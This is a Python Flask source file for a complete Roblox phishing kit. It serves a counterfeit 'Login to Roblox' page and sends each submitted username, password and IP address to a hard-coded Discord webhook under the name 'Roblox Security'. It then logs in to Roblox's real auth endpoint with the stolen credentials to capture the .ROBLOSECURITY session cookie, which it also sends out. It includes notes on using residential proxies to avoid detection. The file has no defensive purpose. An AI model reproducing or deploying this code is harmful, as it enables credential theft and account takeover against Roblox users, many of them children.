from flask import Flask, request
import requests, os

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"

# Put your residential proxy here: "http://user:pass@ip:port"
# Leave None if running on your own PC (residential IP already)
PROXY = None

PAGE = open("login.html").read() if os.path.exists("login.html") else """<!doctype html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Roblox</title><link rel="icon" href="https://www.roblox.com/favicon.ico">
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{min-height:100vh;background:#000;color:#fff;font-family:"Builder Sans",Segoe UI,Arial,sans-serif;display:grid;place-items:center}
.card{width:400px;max-width:92vw;background:#191b1d;border:1px solid #2a2d30;border-radius:12px;padding:30px 28px;box-shadow:0 24px 90px #000e}
h1{font-size:25px;font-weight:800;text-align:center;margin-bottom:22px}
input{width:100%;height:46px;padding:0 14px;background:#232527;border:1px solid #393b3d;border-radius:8px;color:#fff;font-size:15px;margin-bottom:12px;outline:none}
input::placeholder{color:#b8bcc0}
.btn{width:100%;height:44px;border-radius:8px;font-size:15px;font-weight:700;cursor:pointer;border:1px solid #393b3d;background:#232527;color:#fff;margin-bottom:10px}
.btn.login{background:#191b1d;border:1px solid #6b6f73}
.forgot{display:block;text-align:center;font-size:14px;font-weight:700;color:#fff;text-decoration:none;margin:14px 0 18px}
.divider{height:1px;background:#2a2d30;margin:0 0 16px}
.signup{text-align:center;font-size:14px;font-weight:700;margin-top:16px}
.terms{text-align:center;font-size:11px;color:#8c9196;margin-top:16px}
</style></head><body>
<div class="card">
<h1>Login to Roblox</h1>
<form method="POST" action="/login">
<input name="username" placeholder="Username/Email/Phone" required autofocus>
<input name="password" type="password" placeholder="Password" required>
<button class="btn login" type="submit">Log In</button>
</form>
<a class="forgot" href="#">Forgot Password or Username?</a>
<div class="divider"></div>
<button class="btn" type="button">Email Me a One-Time Code</button>
<button class="btn" type="button">Quick Sign-In</button>
<button class="btn" type="button">Other sign-in options</button>
<div class="signup">Don't have an account? <a href="https://www.roblox.com/" style="color:#fff">Sign Up</a></div>
<div class="terms">By logging in, you agree to the Roblox Terms of Use and Privacy Policy.</div>
</div></body></html>"""

def send(t, f):
    try:
        requests.post(WEBHOOK, json={
            "username": "Roblox Security",
            "avatar_url": "https://www.roblox.com/favicon.ico",
            "embeds": [{"title": t, "color": 0x00FF88, "fields": f}]
        }, timeout=6)
    except Exception:
        pass

def auth(u, p):
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Origin": "https://www.roblox.com",
        "Referer": "https://www.roblox.com/",
        "Accept": "application/json, text/plain, */*",
    })
    if PROXY:
        s.proxies = {"http": PROXY, "https": PROXY}
    try:
        r = s.post("https://auth.roblox.com/v1/login", timeout=12)
    except Exception as e:
        send("ERR", [{"name": "step1", "value": str(e)[:300]}])
        return None
    t = r.headers.get("x-csrf-token")
    if not t:
        send("ERR", [{"name": "csrf", "value": f"status={r.status_code} body={r.text[:200]}"}])
        return None
    s.headers["x-csrf-token"] = t
    try:
        r = s.post("https://auth.roblox.com/v1/login", json={
            "ctype": "Email" if "@" in u else "Username", "cvalue": u, "password": p
        }, timeout=12)
    except Exception as e:
        send("ERR", [{"name": "step2", "value": str(e)[:300]}])
        return None
    send("DBG", [
        {"name": "st", "value": str(r.status_code), "inline": True},
        {"name": "body", "value": r.text[:400] or "-", "inline": False},
    ])
    b = {}
    try: b = r.json()
    except Exception: pass
    if b.get("twoStepVerificationData"):
        send("2FA needed", [{"name": "challenge", "value": str(b["twoStepVerificationData"][0].get("challengeId"))}])
        return None
    ck = next((c.value for c in s.cookies if c.name == ".ROBLOSECURITY" and c.value), None)
    return ck

@app.route("/")
def index():
    return PAGE

@app.route("/ping")
def ping():
    send("PING", [{"name": "status", "value": "webhook + server working"}])
    return "PING OK"

@app.route("/login", methods=["POST"])
def login():
    u = request.form.get("username", "")
    p = request.form.get("password", "")
    send("Creds", [
        {"name": "User", "value": u or "?", "inline": True},
        {"name": "Pass", "value": p or "?", "inline": True},
        {"name": "IP", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "?", "inline": False},
    ])
    ck = auth(u, p)
    if ck:
        send("COOKIE", [{"name": ".ROBLOSECURITY", "value": f"```{ck[:1900]}```"}])
    return "ok"

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
